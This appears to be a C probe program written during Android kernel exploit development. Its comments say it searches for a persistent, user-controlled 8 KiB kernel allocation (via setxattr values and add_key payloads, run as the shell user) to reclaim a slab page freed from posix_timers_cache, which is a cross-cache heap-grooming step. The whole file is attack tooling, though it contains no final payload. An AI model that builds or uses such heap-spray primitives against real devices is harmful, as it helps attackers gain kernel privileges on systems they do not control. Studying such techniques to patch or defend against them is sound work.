// Which 8 KiB kmalloc we can drive as uid 2000 under SELinux enforcing?
// We need a *persistent*, fully user-controlled 8192-byte kmalloc object so that
// new_slab() -> alloc_pages(order 1) takes the order-1 slab page that
// posix_timers_cache just returned to the buddy allocator.
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/types.h>
#include <sys/xattr.h>
#include <unistd.h>

#ifndef SYS_add_key
#define SYS_add_key 217
#endif
#ifndef SYS_keyctl
#define SYS_keyctl 219
#endif
#define KEY_SPEC_PROCESS_KEYRING (-2)

static long add_key_(const char *type, const char *desc, const void *payload,
                     size_t plen, int ringid)
{
    return syscall(SYS_add_key, type, desc, payload, plen, ringid);
}

int main(void)
{
    static char buf[9000];
    const char *path = "/data/local/tmp/x8k";
    int fd, rc;

    memset(buf, 0x41, sizeof(buf));
    fd = open(path, O_RDWR | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) {
        printf("open %s: %d (%s)\n", path, errno, strerror(errno));
    } else {
        close(fd);
        for (size_t len = 8144; len >= 4096; len -= 1024) {
            rc = setxattr(path, "user.pad", buf, len, 0);
            printf("setxattr(len=%zu) = %d errno=%d (%s)\n", len, rc,
                   rc ? errno : 0, rc ? strerror(errno) : "ok");
            if (rc == 0) {
                char *chk = malloc(len);
                ssize_t n = getxattr(path, "user.pad", chk, len);
                printf("  getxattr -> %zd (content %s)\n", n,
                       (n > 0 && chk[0] == 0x41) ? "match" : "differ");
                free(chk);
                removexattr(path, "user.pad");
            }
        }
    }

    for (size_t len = 8168; len >= 4096; len -= 1024) {
        rc = (int)add_key_("user", "k8", buf, len, KEY_SPEC_PROCESS_KEYRING);
        printf("add_key(len=%zu) = %d errno=%d (%s)\n", len, rc,
               rc < 0 ? errno : 0, rc < 0 ? strerror(errno) : "ok");
        if (rc > 0) {
            syscall(SYS_keyctl, 3 /* KEYCTL_REVOKE */, rc, 0, 0, 0);
        }
    }
    return 0;
}
